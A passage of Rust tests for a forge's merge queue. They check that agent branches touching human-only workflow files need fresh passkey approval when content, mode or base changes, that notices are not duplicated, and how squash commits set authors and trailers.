        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap();
        step(&f.forge).unwrap();
        let cand = f.entry("agent/human").sha.unwrap();
        f.note_on(&cand, "refs/heads/agent/human", "pass", 2, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        let e = f.entry("agent/human");
        assert_eq!(e.state, "dropped", "{e:?}");
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()), "main did not move on the old signature");
        assert_eq!(waiting_passkeys(&f), 1, "a new ask, for the merged version");
        let action: String = crate::store::open(&f.forge.root.dir).unwrap().query_row("SELECT action FROM approvals WHERE state = 'waiting'", [], |r| r.get(0)).unwrap();
        assert!(action.contains(&cand) && action.contains("changing human-only paths: .mf/workflows/build.yml ("), "only build.yml, what lands against main: {action}");
        // mf-elq1: the signed request's link says so, and leads to the one for the merged version.
        let ids = |state: &str| -> String { crate::store::open(&f.forge.root.dir).unwrap().query_row("SELECT id FROM approvals WHERE state = ?1", [state], |r| r.get(0)).unwrap() };
        let old = crate::passkeys::approve_options(&f.forge.root, &ids("approved")).unwrap();
        assert_eq!((old["state"].as_str(), old["current"].as_str()), (Some("approved"), Some(format!("/ui/approve/{}", ids("waiting")).as_str())), "{old}");
    }

    #[test]
    fn a_type_change_main_made_under_a_signed_branch_is_asked_again_at_merge() {
        // mf-o17n review (the reviewer's repro): main M0 has build.yml as a file; M1 on a branch makes
        // it a symlink with the same blob; O on M1 makes it executable, same blob again. Signed while
        // main is M0 (file -> executable). Once M1 is main, O really turns a symlink into an
        // executable file: the digest hashes the tree entries, so that is another action and the old
        // signature doesn't merge it; signing the new one does. Through forge.merge (mf's approvals).
        const W: &str = ".mf/workflows/build.yml";
        let f = fx();
        enrol_alex(&f);
        f.commit_file("main", Some("main"), crate::policy::PATH, "human_only = [\".mf/workflows/**\"]\n");
        let m0 = f.commit_file("main", None, W, "foo");
        let b = git::blob_id(&f.bare, &m0, W).unwrap().unwrap();
        let m1 = f.commit_entry("agent/link", Some("main"), "120000", W, &b);
        let o = f.commit_entry("agent/human", Some(&m1), "100755", W, &b);
        let paths = crate::policy::human_only_changes(&f.bare, Some(&m0), &o).unwrap();
        assert_eq!(paths, vec![W.to_string()]);
        approve_passkey(&f, "signed-on-m0", "refs/heads/agent/human", &o, &paths, "approved");
        // M1 lands, with its own signature.
        assert!(std::process::Command::new("git").arg("--git-dir").arg(&f.bare).args(["update-ref", "refs/heads/main", &m1]).status().unwrap().success());
        f.note_on(&o, "refs/heads/agent/human", "pass", 1, "2999-01-01T00:00:00Z");
        f.forge.review_with_queue(&f.owner, "r", "agent/human", "approve", None, true).unwrap();
        match f.forge.merge(&f.owner, "r", "agent/human").unwrap_err() {
            crate::base::Error::Refused(v) => assert_eq!(v["approval"]["state"], "waiting", "{v}"),
            other => panic!("expected a passkey refusal: {other:?}"),
        }
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(m1.as_str()), "main did not move on the old signature");
        passkey_approved(&f, "refs/heads/agent/human", &o);
        f.forge.merge(&f.owner, "r", "agent/human").unwrap();
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(o.as_str()), "the new signature lands it");
    }

    #[test]
    fn a_mode_or_type_change_past_an_approved_head_needs_a_fresh_passkey() {
        // mf-o17n review: the approval doesn't carry to a head whose protected file holds the same
        // blob with an executable bit or as a symlink.
        const W: &str = ".mf/workflows/build.yml";
        let f = fx();
        let (head, paths) = human_only_branch(&f);
        approve_passkey(&f, "old-passkey", "refs/heads/agent/human", &head, &paths, "approved");
        assert_eq!(passkey_needed(&f.forge, &f.bare, "r", "refs/heads/agent/human", &head, "alex").unwrap(), None, "signed");
        let b = git::blob_id(&f.bare, &head, W).unwrap().unwrap();
        let exec = f.commit_entry("agent/human", None, "100755", W, &b);
        assert!(passkey_needed(&f.forge, &f.bare, "r", "refs/heads/agent/human", &exec, "alex").unwrap().is_some(), "an executable bit is another change");
        let link = f.commit_entry("agent/human", Some(&head), "120000", W, &b);
        assert!(passkey_needed(&f.forge, &f.bare, "r", "refs/heads/agent/human", &link, "alex").unwrap().is_some(), "a symlink is another change");
    }

    #[test]
    fn an_ask_waiting_over_the_digest_change_ends_in_one_fresh_ask_and_never_merges_on_the_old_text() {
        // mf-o17n review: after the deploy that hashes tree entries, an ask (and its ask key) made
        // with the old blob-only digest no longer matches. The branch is asked once afresh, asking
        // again finds that same ask (no loop), and signing the old text merges nothing.
        let f = fx();
        let (head, paths) = human_only_branch(&f);
        let (url, got) = crate::testfx::fake_gateway();
        told_alex(&f, &url);
        let full = "refs/heads/agent/human";
        // The old ask told of this head.
        crate::store::mark_merge_ready_seen(&crate::store::open(&f.forge.root.dir).unwrap(), "r", full, &head, chrono::Utc::now().timestamp()).unwrap();
        let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
        let blob = |c: &str| git::blob_id(&f.bare, c, &paths[0]).unwrap().unwrap();
        use sha2::{Digest, Sha256};
        let old_digest = hex::encode(Sha256::digest(format!("{}\0{}\0{}\n", paths[0], blob(&main), blob(&head))));
        let old_action = crate::policy::merge_action("r", full, &head, &paths, &old_digest);
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        let now = chrono::Utc::now().timestamp();
        c.execute(
            "INSERT INTO approvals (id, user, action, asked_by, nonce, state, created, expires) VALUES ('before-deploy', 'alex', ?1, 'mf-queue', X'00', 'waiting', ?2, ?3)",
            rusqlite::params![old_action, now, now + 3600],
        )
        .unwrap();
        crate::store::set_passkey_asked(&c, "r", full, "alex", &old_digest, "before-deploy", &old_action).unwrap();
        let fresh = || -> Vec<String> {
            let c = crate::store::open(&f.forge.root.dir).unwrap();
            let mut st = c.prepare("SELECT action FROM approvals WHERE state = 'waiting' AND id != 'before-deploy'").unwrap();
            st.query_map([], |r| r.get(0)).unwrap().map(|r| r.unwrap()).collect()
        };
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap_err();
        let asked = fresh();
        assert_eq!(asked.len(), 1, "one fresh ask: {asked:?}");
        assert_ne!(asked[0], old_action);
        for _ in 0..2 {
            add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap_err();
            sweep_when_green_all(&f.forge).unwrap();
        }
        assert_eq!(fresh(), asked, "asking again finds the same ask");
        assert_eq!(passkey_notices(&got), 1, "the fresh ask is told once, though the head was told of the old one");
        c.execute("UPDATE approvals SET state = 'approved' WHERE id = 'before-deploy'", []).unwrap();
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap_err();
        assert!(load(&f.forge).unwrap().iter().all(|e| !e.open()), "not queued on the old text");
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()));
        passkey_approved(&f, full, &head);
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap();
        assert!(f.entry("agent/human").open(), "queued on the new signature");
    }

    /// mf's config with a [wake] gateway that tells alex, linked.
    fn told_alex(f: &crate::testfx::Fx, url: &str) {
        std::fs::write(&f.forge.root.config, format!("[web]\norigin = \"http://localhost:1234\"\nrp_id = \"localhost\"\n[wake]\ngateway = \"{url}\"\nowners = [\"alex\"]\n")).unwrap();
        crate::store::identity_set(&crate::store::open(&f.forge.root.dir).unwrap(), "alex", crate::wake::WICKET, "spiffe://t/z/wicket-owner/a/alex").unwrap();
    }

    /// The needs_passkey notices the fake gateway got, once any in flight have arrived.
    fn passkey_notices(got: &std::sync::Arc<std::sync::Mutex<Vec<serde_json::Value>>>) -> usize {
        std::thread::sleep(Duration::from_millis(500));
        got.lock().unwrap().iter().filter(|m| m["body"]["kind"] == "needs_passkey").count()
    }

    #[test]
    fn a_second_ask_at_landing_for_a_head_already_told_of_is_told_once() {
        // mf-o17n review: alex signed H (build.yml v0 -> high, H on a branch `low` that also changes
        // it) while main was M0. `low` lands; H is one commit on main, so the candidate is H itself,
        // and the landing (from main) is low -> high: asked again, for a head told of already. That
        // new ask is told once; sweeps after it tell nothing more. Kills: the old condition (told
        // per head only), under which nobody heard of the second ask.
        const W: &str = ".mf/workflows/build.yml";
        let f = fx();
        let (url, got) = crate::testfx::fake_gateway();
        enrol_alex(&f);
        told_alex(&f, &url);
        f.commit_file("main", Some("main"), crate::policy::PATH, "human_only = [\".mf/workflows/**\"]\n");
        f.commit_file("main", None, W, "v0\n");
        let low = f.commit_file("agent/low", Some("main"), W, "low\n");
        let head = f.commit_file("agent/human", Some(&low), W, "high\n");
        f.note_on(&head, "refs/heads/agent/human", "pass", 1, "2999-01-01T00:00:00Z");
        f.forge.review_with_queue(&f.owner, "r", "agent/human", "approve", None, true).unwrap();
        add_when_green(&f.forge, &f.owner, "r", &["agent/human".to_string()]).unwrap();
        assert_eq!(passkey_notices(&got), 1, "the first ask is told");
        passkey_approved(&f, "refs/heads/agent/human", &head);
        sweep_when_green_all(&f.forge).unwrap();
        assert!(f.entry("agent/human").open(), "queued on the signature");
        assert!(std::process::Command::new("git").arg("--git-dir").arg(&f.bare).args(["update-ref", "refs/heads/main", &low]).status().unwrap().success());
        for _ in 0..3 {
            step(&f.forge).unwrap();
            if !f.entry("agent/human").open() {
                break;
            }
        }
        let e = f.entry("agent/human");
        assert_eq!((e.state.as_str(), e.sha.as_deref()), ("dropped", Some(head.as_str())), "refused at landing, its candidate H itself: {e:?}");
        assert!(e.why.contains("queues by itself"), "{}", e.why);
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(low.as_str()), "main did not move");
        for _ in 0..3 {
            sweep_when_green_all(&f.forge).unwrap();
        }
        assert_eq!(waiting_passkeys(&f), 1, "one new ask");
        assert_eq!(passkey_notices(&got), 2, "the new ask is told once, and only once");
    }

    #[test]
    fn a_failed_ask_never_repeats_a_notice_nor_uses_up_the_one_with_the_link() {
        // mf-o17n review: a failed ask has no link and no record. It told with an empty link on
        // every sweep (for an ask replacing another version's), and a first one counted the head as
        // told, so nobody got the link once the ask worked. Now: over failing sweeps, at most one
        // notice per head (a first ask's, saying it waits, with no link); once the ask works, one
        // with the link; then none. Also when recording the ask fails: no repeat.
        for (case, replacing, fail, op) in [
            ("first ask", false, "approvals", "INSERT"),
            ("replacing, head told", true, "approvals", "INSERT"),
            ("record fails", true, "passkey_asked", "INSERT"),
            ("record's delete fails", true, "passkey_asked", "DELETE"),
        ] {
            let f = fx();
            let (head, paths) = human_only_branch(&f);
            let (url, got) = crate::testfx::fake_gateway();
            told_alex(&f, &url);
            let full = "refs/heads/agent/human";
            let c = crate::store::open(&f.forge.root.dir).unwrap();
            crate::store::passkey_asked(&c, "r", full, "alex", "").unwrap();
            if replacing {
                crate::store::set_passkey_asked(&c, "r", full, "alex", &"0".repeat(64), "older", "an older version").unwrap();
                crate::store::mark_merge_ready_seen(&c, "r", full, &head, chrono::Utc::now().timestamp()).unwrap();
            }
            c.execute_batch(&format!("CREATE TRIGGER no_asks BEFORE {op} ON {fail} BEGIN SELECT RAISE(ABORT, 'failing in this test'); END;")).unwrap();
            let ask = || ask_passkey(&f.forge, &f.bare, "r", full, &head, &paths, "alex", "mf-queue");
            let rows = || -> Vec<String> {
                let mut st = c.prepare("SELECT digest FROM passkey_asked WHERE git_ref = ?1").unwrap();
                st.query_map([full], |r| r.get(0)).unwrap().map(|r| r.unwrap()).collect()
            };
            for _ in 0..3 {
                ask();
            }
            if replacing {
                // A record that failed, at its insert or at its delete, is taken back whole: only
                // the earlier version's row, so the next recorded ask is still another version.
                assert_eq!(rows(), vec!["0".repeat(64)], "{case}: only the old row");
            }
            let failing = passkey_notices(&got);
            assert!(failing <= 1, "{case}: at most one notice while it fails, got {failing}");
            if replacing {
                assert_eq!(failing, 0, "{case}: the head was told of already");
            }
            c.execute_batch("DROP TRIGGER no_asks;").unwrap();
            assert!(!ask().is_empty(), "{case}: the ask works");
            for _ in 0..3 {
                ask();
            }
            assert_eq!(passkey_notices(&got), failing + 1, "{case}: one more notice, once");
            assert_eq!(rows().len(), 1, "{case}: one row, this version's");
            let sent = got.lock().unwrap().clone();
            let last = sent.iter().rev().find(|m| m["body"]["kind"] == "needs_passkey").unwrap();
            assert!(!last["body"]["approve"].as_str().unwrap_or("").is_empty(), "{case}: with its link: {last}");
        }
    }

    #[test]
    fn a_held_merge_of_a_protected_name_that_isnt_utf8_says_why_to_merge_the_queue_and_the_page() {
        // mf-o17n review: a held branch says why, not only mf's log.
        use std::os::unix::ffi::OsStrExt;
        let f = fx();
        enrol_alex(&f);
        f.commit_file("main", Some("main"), crate::policy::PATH, "human_only = [\".mf/workflows/**\"]\n");
        let main = git::resolve(&f.bare, MAIN).unwrap();
        f.git(&["checkout", "-q", "-B", "agent/bad", "main"]);
        let p = f.d.path().join("w").join(std::ffi::OsStr::from_bytes(b".mf/workflows/b\xffd.yml"));
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, "x\n").unwrap();
        f.git(&["add", "-A"]);
        f.git(&["commit", "-q", "-m", "a name"]);
        let head = f.publish("agent/bad");
        f.note_on(&head, "refs/heads/agent/bad", "pass", 1, "2999-01-01T00:00:00Z");
        f.forge.review_with_queue(&f.owner, "r", "agent/bad", "approve", None, true).unwrap();
        match f.forge.merge(&f.owner, "r", "agent/bad").unwrap_err() {
            crate::base::Error::Refused(v) => assert!(v["error"].as_str().unwrap_or("").contains(r"b\xffd.yml"), "{v}"),
            other => panic!("expected a refusal: {other:?}"),
        }
        let err = format!("{:#}", add(&f.forge, &f.owner, "r", &["agent/bad".to_string()], false).unwrap_err());
        assert!(err.contains(r"b\xffd.yml") && err.contains("UTF-8"), "{err}");
        assert!(load(&f.forge).unwrap().iter().all(|e| !e.open()));
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap(), main);
        let _ = f.forge.queue(Some("r")).unwrap();
        let row = f.forge.queue(Some("r")).unwrap().as_array().unwrap().iter().find(|b| b["ref"] == "refs/heads/agent/bad").cloned().unwrap();
        assert!(row["why"].as_str().unwrap_or("").contains(r"b\xffd.yml"), "{row}");
    }

    type NoticeLog = std::sync::Arc<std::sync::Mutex<Vec<serde_json::Value>>>;

    fn review_notice_case(branch: &str, reply: crate::testfx::PrincipalsReply) -> (crate::testfx::Fx, NoticeLog, NoticeLog) {
        let f = fx();
        let (url, got, asked) = crate::testfx::fake_gateway_principals(reply);
        std::fs::write(&f.forge.root.config, format!("[wake]\ngateway = \"{url}\"\n")).unwrap();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        crate::store::identity_set(&c, "rev1", crate::wake::WICKET, "spiffe://t/z/wicket-review/a/rev1").unwrap();
        let sha = f.commit(branch, Some("main"), "work");
        let full = format!("refs/heads/{branch}");
        crate::store::set_branch_caller(&c, "r", &full, "reviewer", "spiffe://t/z/wicket-review/a/rev1", None, true).unwrap();
        f.note_on(&sha, &full, "pass", 22, "2026-12-01T00:00:00Z");
        (f, got, asked)
    }

    #[test]
    fn a_dropped_head_does_not_get_a_merge_ready_notice_but_a_new_approved_green_head_does() {
        // mf-hqyz: once the queue has dropped this head, queue_dropped already reached its
        // owner/queuer; the 15-minute merge-ready notice stays quiet for that head. A new head
        // after the drop follows the normal rule.
        let branch = "agent/mf-hqyz-dropped";
        let (f, got) = {
            let (f, got, _) = review_notice_case(branch, crate::testfx::PrincipalsReply::Answer(serde_json::json!({"principals": []})));
            (f, got)
        };
        let full = format!("refs/heads/{branch}");
        f.forge.review_with_queue(&f.owner, "r", branch, "approve", None, true).unwrap();
        crate::store::set_branch_caller(&crate::store::open(&f.forge.root.dir).unwrap(), "r", &full, "reviewer", "spiffe://t/z/wicket-review/a/rev1", None, true).unwrap();
        f.queue(branch);
        step(&f.forge).unwrap();
        own(&f.forge, &f.owner, "r", branch, "test drop").unwrap();
        let e = f.entry(branch);
        assert_eq!((e.state.as_str(), e.approved.as_deref()), ("dropped", Some(git::resolve(&f.bare, &full).unwrap().unwrap().as_str())), "its approved head matches the drop: {e:?}");
        let _ = f.forge.queue(Some("r")).unwrap();
        std::thread::sleep(Duration::from_millis(400));
        assert!(got.lock().unwrap().iter().all(|m| m["body"]["kind"] != "merge_ready"), "no merge_ready for the dropped head: {:?}", got.lock().unwrap());
        // A new green approved head is not the dropped head: it is told normally.
        let next = f.commit_file(branch, None, "next.txt", "new head");
        f.note_on(&next, &full, "pass", 23, "2026-12-01T00:00:00Z");
        f.forge.review_with_queue(&f.owner, "r", branch, "approve", None, true).unwrap();
        crate::store::set_branch_caller(&crate::store::open(&f.forge.root.dir).unwrap(), "r", &full, "reviewer", "spiffe://t/z/wicket-review/a/rev1", None, true).unwrap();
        let _ = f.forge.queue(Some("r")).unwrap();
        let deadline = std::time::Instant::now() + Duration::from_secs(10);
        loop {
            let ready: Vec<serde_json::Value> = got.lock().unwrap().iter().filter(|m| m["body"]["kind"] == "merge_ready").cloned().collect();
            if ready.len() == 1 {
                assert_eq!((ready[0]["body"]["branch"].as_str(), ready[0]["body"]["sha"].as_str()), (Some(branch), Some(next.as_str())), "{ready:?}");
                break;
            }
            assert!(std::time::Instant::now() < deadline, "no merge_ready for the new head: {:?}", got.lock().unwrap());
            std::thread::sleep(Duration::from_millis(20));
        }
    }

    #[test]
    fn a_head_dropped_before_it_was_approved_still_gets_merge_ready_once_approved_and_green() {
        // H1 was queued and approved; the branch moved to H2, which nobody had approved, and the
        // queue dropped that entry. H2 was then approved with --no-queue and green: the merge-ready
        // notice is skipped only when the dropped head itself was approved when dropped, so H2
        // must be told (nobody heard queue_dropped for H2's approval).
        let branch = "agent/mf-hqyz-moved-unapproved";
        let (f, got, _) = review_notice_case(branch, crate::testfx::PrincipalsReply::Answer(serde_json::json!({"principals": []})));
        let full = format!("refs/heads/{branch}");
        let h1 = git::resolve(&f.bare, &full).unwrap().unwrap();
        f.queue(branch);
        step(&f.forge).unwrap();
        let approved_before = f.entry(branch).approved.clone();
        assert_eq!(approved_before.as_deref(), Some(h1.as_str()), "H1 is the approved head");
        let h2 = f.commit_file(branch, None, "next.txt", "H2");
        step(&f.forge).unwrap();
        let e = f.entry(branch);
        assert_eq!((e.state.as_str(), e.approved.as_deref()), ("dropped", Some(h1.as_str())), "dropped as never reviewed on H2, still approved only on H1: {e:?}");
        assert!(e.why.contains("never reviewed"), "{}", e.why);
        // Now H2 is approved with --no-queue and is green with the old note time.
        f.note_on(&h2, &full, "pass", 24, "2026-12-01T00:00:00Z");
        f.forge.review_with_queue(&f.owner, "r", branch, "approve", None, true).unwrap();
        crate::store::set_branch_caller(&crate::store::open(&f.forge.root.dir).unwrap(), "r", &full, "reviewer", "spiffe://t/z/wicket-review/a/rev1", None, true).unwrap();
        let _ = f.forge.queue(Some("r")).unwrap();
        let deadline = std::time::Instant::now() + Duration::from_secs(10);
        loop {
            let ready: Vec<serde_json::Value> = got.lock().unwrap().iter().filter(|m| m["body"]["kind"] == "merge_ready").cloned().collect();
            if ready.len() == 1 {
                assert_eq!((ready[0]["body"]["branch"].as_str(), ready[0]["body"]["sha"].as_str()), (Some(branch), Some(h2.as_str())), "{ready:?}");
                break;
            }
            assert!(std::time::Instant::now() < deadline, "H2 was approved after the drop and must be told: {:?}", got.lock().unwrap());
            std::thread::sleep(Duration::from_millis(20));
        }
    }

    #[test]
    fn a_merge_ready_notice_sends_as_today_when_the_drop_cannot_be_read() {
        let branch = "agent/mf-hqyz-unreadable-drop";
        let (f, got, _) = review_notice_case(branch, crate::testfx::PrincipalsReply::Answer(serde_json::json!({"principals": []})));
        let full = format!("refs/heads/{branch}");
        let sha = git::resolve(&f.bare, &full).unwrap().unwrap();
        f.forge.review_with_queue(&f.owner, "r", branch, "approve", None, true).unwrap();
        crate::store::set_branch_caller(&crate::store::open(&f.forge.root.dir).unwrap(), "r", &full, "reviewer", "spiffe://t/z/wicket-review/a/rev1", None, true).unwrap();
        db(&f.forge).unwrap().execute("DROP TABLE merge_queue", []).unwrap();
        assert!(crate::wake::review_merge_ready(&f.forge.root, "r", &full, &sha), "unreadable queue rows send as today");
        let sent = crate::testfx::messages(&got, 1);
        assert_eq!(sent.len(), 1, "{sent:?}");
        assert_eq!((sent[0]["body"]["kind"].as_str(), sent[0]["body"]["branch"].as_str()), (Some("merge_ready"), Some(branch)), "{sent:?}");
    }

    #[test]
    fn batch_failed_skips_a_hibernated_author_and_tells_an_awake_one() {
        // mf-hqyz: batch_failed is one of the notices nobody has to act on when its author sleeps
        // (queue_dropped still wakes them); a running author gets it as before.
        let f = fx();
        let (url, got, _asked) = crate::testfx::fake_gateway_principals(crate::testfx::PrincipalsReply::Answer(serde_json::json!({
            "principals": [
                { "id": "spiffe://t/z/wicket-dev/a/dev1", "state": "hibernated" },
                { "id": "spiffe://t/z/wicket-dev/a/dev2", "state": "running" },
            ],
        })));
        std::fs::write(&f.forge.root.config, format!("[wake]\ngateway = \"{url}\"\n")).unwrap();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "claim_wait_s = 300\n");
        f.main_green();
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        for (actor, id) in [("dev1", "spiffe://t/z/wicket-dev/a/dev1"), ("dev2", "spiffe://t/z/wicket-dev/a/dev2")] {
            crate::store::identity_set(&c, actor, crate::wake::WICKET, id).unwrap();
        }
        let names = [("agent/mf-hqyz-batch-sleep", "dev1"), ("agent/mf-hqyz-batch-awake", "dev2")];
        for (b, owner) in names {
            f.commit(b, Some("main"), b.rsplit('-').next().unwrap());
            crate::store::set_branch_owner(&c, "r", &format!("refs/heads/{b}"), owner).unwrap();
            f.queue(b);
        }
        step(&f.forge).unwrap();
        let top = f.entry(names[1].0).sha.unwrap();
        f.note_on(&top, &format!("refs/heads/{}", names[1].0), "fail", 41, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        let sent = crate::testfx::messages(&got, 1);
        std::thread::sleep(Duration::from_millis(300));
        let failed: Vec<_> = sent.iter().filter(|m| m["body"]["kind"] == "batch_failed").collect();
        assert_eq!(failed.len(), 1, "only the awake author hears: {:?}", got.lock().unwrap());
        assert_eq!(failed[0]["to"], "spiffe://t/z/wicket-dev/a/dev2", "{}", failed[0]);
        assert_eq!(failed[0]["body"]["branch"], names[1].0, "{}", failed[0]);
    }

    #[test]
    fn a_branch_that_changed_past_its_approved_patch_needs_a_fresh_passkey() {
        // mf-wbi.6: an extra non-human-only commit changes the branch's own patch, so the old
        // approval over the same human-only file does not carry and merge asks again.
        let f = fx();
        let (head, paths) = human_only_branch(&f);
        approve_passkey(&f, "old-passkey", "refs/heads/agent/human", &head, &paths, "approved");
        let head2 = f.commit_file("agent/human", None, "NOTES", "more\n");
        assert_ne!(head2, head);
        f.note_on(&head2, "refs/heads/agent/human", "pass", 2, "2999-01-01T00:00:00Z");
        let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
        let st = f.forge.status("r", "agent/human").unwrap();
        assert_eq!(st["approved"], false, "reviewer approval did not carry to a different patch: {st}");
        let new_paths = crate::policy::human_only_changes(&f.bare, Some(&main), &head2).unwrap();
        approve_passkey(&f, "new-waiting", "refs/heads/agent/human", &head2, &new_paths, "waiting");
        let err = f.forge.merge(&f.owner, "r", "agent/human").unwrap_err();
        match err {
            crate::base::Error::Refused(v) => assert!(v["error"].as_str().unwrap_or("").contains("passkey"), "{v}"),
            other => panic!("expected a passkey refusal: {other:?}"),
        }
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()), "main did not move");
    }


    /// A commit on `branch` by a chosen author, pushing to the fixture's bare repo.
    #[allow(clippy::too_many_arguments)]
    fn commit_as_author(f: &crate::testfx::Fx, branch: &str, from: Option<&str>, file: &str, body: &str, name: &str, email: &str, msg: &str) -> String {
        if let Some(b) = from {
            f.git(&["checkout", "-q", "-B", branch, b]);
        }
        let path = f.d.path().join("w").join(file);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, body).unwrap();
        f.git(&["add", "-A"]);
        f.git(&["-c", &format!("user.name={name}"), "-c", &format!("user.email={email}"), "commit", "-q", "-m", msg]);
        f.publish(branch)
    }

    /// One `git --git-dir <bare>` command's trimmed output.
    fn bare_git(f: &crate::testfx::Fx, args: &[&str]) -> String {
        let o = crate::testfx::git_bounded(std::process::Command::new("git").arg("--git-dir").arg(&f.bare).args(args));
        assert!(o.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&o.stderr));
        String::from_utf8_lossy(&o.stdout).trim_end().to_string()
    }

    #[test]
    fn commit_author_setting_sets_both_identities_and_one_trailer_block_with_the_pusher() {
        let f = crate::testfx::fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "commit_author = \"Alex Stapleton <alex@example.com>\"\n");
        let _c1 = commit_as_author(
            &f, "agent/feat", Some("main"), "a",
            "First prose.\n\nSigned-off-by: dev-a <dev-a@mf>\nCo-authored-by: Claude <noreply@anthropic.com>\nGenerated with [Some AI](https://example.invalid)\nMiddle prose stays.\n",
            "dev-a", "dev-a@mf", "feat: start\n\nFirst prose.\n\nSigned-off-by: dev-a <dev-a@mf>\nCo-authored-by: Claude <noreply@anthropic.com>\nGenerated with [Some AI](https://example.invalid)\nMiddle prose stays.",
        );
        let _c2 = commit_as_author(
            &f, "agent/feat", None, "b",
            "Second prose.\n\nFixes: #7\nCo-authored-by: dev-a <dev-a@agents.local>\n",
            "dev-b", "dev-b@microforge.invalid", "feat: second\n\nSecond prose.\n\nFixes: #7\nCo-authored-by: dev-a <dev-a@agents.local>",
        );
        let head = commit_as_author(
            &f, "agent/feat", None, "c",
            "Third prose.\n\nCo-authored-by: dev-b <dev-b@agents.local>\n",
            "Bob Person", "bob@example.com", "feat: third\n\nThird prose.\n\nCo-authored-by: dev-b <dev-b@agents.local>",
        );
        {
            let c = crate::store::open(&f.forge.root.dir).unwrap();
            crate::store::set_branch_caller(&c, "r", "refs/heads/agent/feat", "pusher", "spiffe://t/z/wicket-dev/a/dev-pusher", None, false).unwrap();
        }
        let before = chrono::Utc::now().timestamp();
        f.queue("agent/feat");
        step(&f.forge).unwrap();
        let after = chrono::Utc::now().timestamp();
        let e = f.entry("agent/feat");
        assert_eq!(e.state, "rebased", "{e:?}");
        let cand = e.sha.unwrap();
        assert_ne!(cand, head, "two or more commits are squashed");
        let (an, ae, cn, ce, at, ct) = {
            let o = bare_git(&f, &["log", "-1", "--format=%an%x00%ae%x00%cn%x00%ce%x00%at%x00%ct", &cand]);
            let v: Vec<&str> = o.split('\0').collect();
            (v[0].to_string(), v[1].to_string(), v[2].to_string(), v[3].to_string(), v[4].parse::<i64>().unwrap(), v[5].parse::<i64>().unwrap())
        };
        assert_eq!((an.as_str(), ae.as_str()), ("Alex Stapleton", "alex@example.com"), "the configured author");
        assert_eq!((cn.as_str(), ce.as_str()), ("Alex Stapleton", "alex@example.com"), "the configured committer");
        assert_eq!(at, ct, "git's squash time for both, no date env override");
        assert!(before <= at && at <= after, "dated at the squash: {at} not in [{before}, {after}]");
        let msg = bare_git(&f, &["log", "-1", "--format=%B", &cand]);
        for prose in ["First prose.", "Middle prose stays.", "Second prose.", "Third prose."] {
            assert!(msg.contains(prose), "{prose:?} missing from {msg}");
        }
        assert!(!msg.contains("Generated with") && !msg.contains("Claude") && !msg.contains("noreply@anthropic.com"), "model/tool line dropped: {msg}");
        assert_eq!(msg.matches("Signed-off-by: dev-a <dev-a@mf>").count(), 1, "moved once: {msg}");
        assert_eq!(msg.matches("Fixes: #7").count(), 1, "moved once: {msg}");
        assert_eq!(msg.matches("Co-authored-by: dev-a <dev-a@agents.invalid>").count(), 1, "two spellings, one agent: {msg}");
        assert_eq!(msg.matches("Co-authored-by: dev-b <dev-b@agents.invalid>").count(), 1, "{msg}");
        assert_eq!(msg.matches("Co-authored-by: Bob Person <bob@example.com>").count(), 1, "{msg}");
        assert_eq!(msg.matches("Co-authored-by: dev-pusher <dev-pusher@agents.invalid>").count(), 1, "the recorded wicket caller who pushed: {msg}");
        assert_eq!(msg.matches("Co-authored-by:").count(), 4, "exactly the other two agents, the person and the pusher: {msg}");
        assert!(!msg.contains("Alex Stapleton"), "never the commit_author itself: {msg}");
        let block = msg.rsplit("\n\n").next().unwrap();
        assert!(block.lines().all(|l| l.contains(": ")), "all trailers in one block at the end: {msg}");
        assert!(block.contains("Signed-off-by: dev-a") && block.contains("Fixes: #7") && block.contains("Co-authored-by: dev-pusher"), "{block}");
        assert!(msg.find("Signed-off-by").unwrap() > msg.find("Middle prose stays.").unwrap(), "moved from the middle to the end: {msg}");
    }

    #[test]
    fn commit_author_bots_and_agents_are_told_apart() {
        let f = crate::testfx::fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "commit_author = \"Alex Stapleton <alex@example.com>\"\n");
        let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
        let squash_branch = |branch: &str, commits: &[(&str, &str, &str)]| -> String {
            let mut head = String::new();
            for (k, (name, email, msg)) in commits.iter().enumerate() {
                let from = if k == 0 { Some(main.as_str()) } else { None };
                head = commit_as_author(&f, branch, from, &format!("{branch}-{k}"), msg, name, email, msg);
            }
            let cand = squash(&f.bare, &head, &main, Some(&main), None, &[], None).unwrap().unwrap();
            bare_git(&f, &["log", "-1", "--format=%an|%ae|%cn|%ce", &cand])
        };
        let bot = ("dependabot[bot]", "49699333+dependabot[bot]@users.noreply.github.com", "bot commit");
        let who = squash_branch("agent/bot", &[bot, bot]);
        assert_eq!(who, "dependabot[bot]|49699333+dependabot[bot]@users.noreply.github.com|Alex Stapleton|alex@example.com", "all one bot: bot author, configured committer");
        let head = git::resolve(&f.bare, "refs/heads/agent/bot").unwrap().unwrap();
        let cand = squash(&f.bare, &head, &main, Some(&main), None, &[], None).unwrap().unwrap();
